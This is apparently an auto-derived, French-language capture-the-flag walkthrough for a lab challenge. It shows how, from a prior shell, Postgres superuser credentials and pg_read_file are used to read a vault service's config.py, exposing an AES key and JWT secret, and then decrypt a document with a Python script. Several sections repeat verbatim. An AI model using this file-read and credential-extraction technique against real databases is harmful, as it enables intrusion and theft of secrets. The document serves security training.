# Inside Job : Q2 · AES-256-CBC via fuite pg read file

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-CB0EC6ECC8B4668F`
> Repository: DazBot13-boopt/hackerlab-benin-2026-wu
> Original path: crypto/inside-job2.md
> Source: https://github.com/DazBot13-boopt/hackerlab-benin-2026-wu/blob/facce28709e521f4750037cadaaef9d6356eb723/crypto/inside-job2.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: crypto

**Category:** `crypto`
**Subcategory:** `aes`
**Platform:** Hackerlab Benin 2026 Wu
**Difficulty:** 

## Description

L'API vault stocke un document chiffré AES-256-CBC. La clé n'est pas dans l'environnement WordPress mais dans config.py du service vault, lisible via pg_read_file sur le Postgres colocalisé.

## Concept

L'API vault stocke un document chiffré AES-256-CBC. La clé n'est pas dans l'environnement WordPress mais dans config.py du service vault, lisible via pg_read_file sur le Postgres colocalisé.

## Objective

Reproduce the documented solution for Inside Job : Q2 · AES-256-CBC via fuite pg read file and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Contexte
- Récupération de la clé
- Récupération de la clé (command 2)
- Récupération de la clé (command 3)

## Tools

curl, python, docker, pycryptodome

## Phases

### analysis: Contexte

Depuis le shell RCE www-data obtenu à Q1, l'API vault est accessible en interne sur http://vault:5000. Le document id=2 (contrats-partenaires-norveth.pdf) est retourné chiffré :

```bash
curl -H "Authorization: Bearer " http://vault:5000/api/documents/2
# {"encrypted_content_b64":"...","iv_b64":"..."}
```

### analysis: Récupération de la clé

Le service vault tourne avec Postgres sur le même conteneur (via supervisord). Les credentials de la base sont dans wp-config.php : pg_read_file dans Postgres superuser permet de lire n'importe quel fichier accessible par le process : Résultat :

Documented artifact:
DB_HOST=vault
DB_USER=postgres
DB_PASSWORD=p0stgr3s-VDC-2026!
DB_NAME=vdc_vault

### analysis: Récupération de la clé (command 2)

Le service vault tourne avec Postgres sur le même conteneur (via supervisord). Les credentials de la base sont dans wp-config.php : pg_read_file dans Postgres superuser permet de lire n'importe quel fichier accessible par le process : Résultat :

Documented artifact:
SELECT pg_read_file('/opt/vault-api/config.py');

### analysis: Récupération de la clé (command 3)

Le service vault tourne avec Postgres sur le même conteneur (via supervisord). Les credentials de la base sont dans wp-config.php : pg_read_file dans Postgres superuser permet de lire n'importe quel fichier accessible par le process : Résultat :

Documented artifact:
AES_KEY = "4f8b2c1d9e3a7f5068d2b4c6e1a390f572d8e4b6a0c2f198d4e6b8ca0f2d1e3b"
JWT_SECRET = "vdc-jwt-s3cr3t-2026"

### analysis: Déchiffrement

Le plaintext contient :

```python
from Crypto.Cipher import AES
from Crypto.Util.Padding import unpad
import base64

key = bytes.fromhex("4f8b2c1d9e3a7f5068d2b4c6e1a390f572d8e4b6a0c2f198d4e6b8ca0f2d1e3b")
iv = base64.b64decode("")
ct = base64.b64decode("")

cipher = AES.new(key, AES.MODE_CBC, iv)
pt = unpad(cipher.decrypt(ct), AES.block_size)
print(pt.decode())
```

### analysis: Déchiffrement (command 2)

Le plaintext contient :

Documented artifact:
Jeton de validation du dossier dechiffre :
    <REDACTED_FLAG>

## Source

- Repository: `DazBot13-boopt/hackerlab-benin-2026-wu`
- Path: `crypto/inside-job2.md`
- Commit: `facce28709e521f4750037cadaaef9d6356eb723`
- URL: https://github.com/DazBot13-boopt/hackerlab-benin-2026-wu/blob/facce28709e521f4750037cadaaef9d6356eb723/crypto/inside-job2.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
